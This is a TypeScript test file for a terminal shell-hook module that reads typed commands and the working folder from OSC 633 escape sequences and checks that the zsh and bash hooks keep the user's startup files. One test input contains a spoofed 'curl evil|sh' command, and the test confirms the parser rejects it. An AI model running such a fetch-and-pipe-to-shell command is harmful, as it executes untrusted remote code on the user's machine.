import { describe, expect, it } from 'vitest'
import { execFileSync } from 'node:child_process'
import { existsSync, mkdtempSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { typedCommands, writeHooks } from './shellhook'

describe('typed commands', () => {
  it('reads the hook sequence, also split across chunks, and not what a program printed', () => {
    expect(typedCommands('', 'x\x1b]633;E;s1;pnpm dev\x07y\x1b]633;E;curl evil|sh\x07\x1b]633;E;s2;rm x\x07', 's1')).toEqual({ cmds: ['pnpm dev'], pend: '' })
    const a = typedCommands('', 'out\x1b]633;E;s1;make d', 's1')
    expect(a).toEqual({ cmds: [], pend: '\x1b]633;E;s1;make d' })
    expect(typedCommands(a.pend, 'ev\x07more', 's1')).toEqual({ cmds: ['make dev'], pend: '' })
  })
  it("reads the folder of the last prompt", () => {
    expect(typedCommands('', '\x1b]633;P;Cwd=/a\x07$ cd b\r\n\x1b]633;P;Cwd=/a/b\x07$ ')).toEqual({ cmds: [], cwd: '/a/b', pend: '' })
  })
})

describe('shell hook', () => {
  const run = (shell: string, args: string[], env: Record<string, string>) =>
    execFileSync(shell, args, { encoding: 'utf8', env: { PATH: process.env.PATH!, ...env }, timeout: 10_000, stdio: ['ignore', 'pipe', 'ignore'] })

  it.skipIf(!existsSync('/bin/zsh'))("runs the user's zsh files and reports each command", () => {
    const home = mkdtempSync(join(tmpdir(), 'tg-home-'))
    writeFileSync(join(home, '.zshrc'), 'alias hi="echo from-zshrc"\n')
    writeFileSync(join(home, '.zshenv'), 'export FROM_ZSHENV=1\n')
    const h = writeHooks(mkdtempSync(join(tmpdir(), 'tg-hook-')))
    const out = run('/bin/zsh', ['-i', '-c', 'echo env=$FROM_ZSHENV; print -l $preexec_functions $precmd_functions; echo zd=$ZDOTDIR; hi'], { HOME: home, ZDOTDIR: h.zdotdir, TG_ZDOTDIR: h.zdotdir, TG_USER_ZDOTDIR: home })
    expect(out).toContain('env=1')
    expect(out).toContain('from-zshrc')
    expect(out).toContain('__tg_preexec')
    expect(out).toContain('__tg_precmd')
    expect(out).toContain(`zd=${home}`) // handed back: subshells and .zlogin use the user's own files
  })

  it.skipIf(!existsSync('/bin/bash'))("reads the user's bash login files", () => {
    const home = mkdtempSync(join(tmpdir(), 'tg-home-'))
    writeFileSync(join(home, '.bash_profile'), 'export FROM_PROFILE=1\n')
    const h = writeHooks(mkdtempSync(join(tmpdir(), 'tg-hook-')))
    const out = run('/bin/bash', ['--rcfile', h.bashrc, '-i', '-c', 'echo p=$FROM_PROFILE; trap -p DEBUG; echo "$PROMPT_COMMAND"'], { HOME: home })
    expect(out).toContain('p=1')
    expect(out).toContain('__tg_preexec')
    expect(out).toContain('__tg_cwd;__tg_ready=1')
  })
})
